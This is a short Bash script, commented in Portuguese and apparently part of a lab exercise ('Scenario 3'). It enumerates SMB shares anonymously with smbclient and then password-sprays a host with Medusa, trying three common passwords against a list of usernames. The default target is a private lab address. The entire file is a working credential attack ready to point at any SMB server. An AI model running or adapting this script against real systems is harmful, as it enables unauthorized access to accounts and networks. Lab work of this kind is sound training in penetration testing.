#!/bin/bash
# Cenario 3 - Enumeracao SMB + password spraying com Medusa
# Uso: ./04-smb-spraying.sh <IP_DO_ALVO>

ALVO="${1:-192.168.56.101}"

echo "[*] Enumerando compartilhamentos SMB em $ALVO..."
smbclient -L "//$ALVO" -N

echo "[*] Password spraying: poucas senhas comuns contra varios usuarios..."
for SENHA in "123456" "senha123" "empresa123"; do
  echo "[*] Testando a senha comum: $SENHA"
  medusa -h "$ALVO" -U wordlists/usuarios.txt -p "$SENHA" -M smbnt -t 2
  sleep 5
done
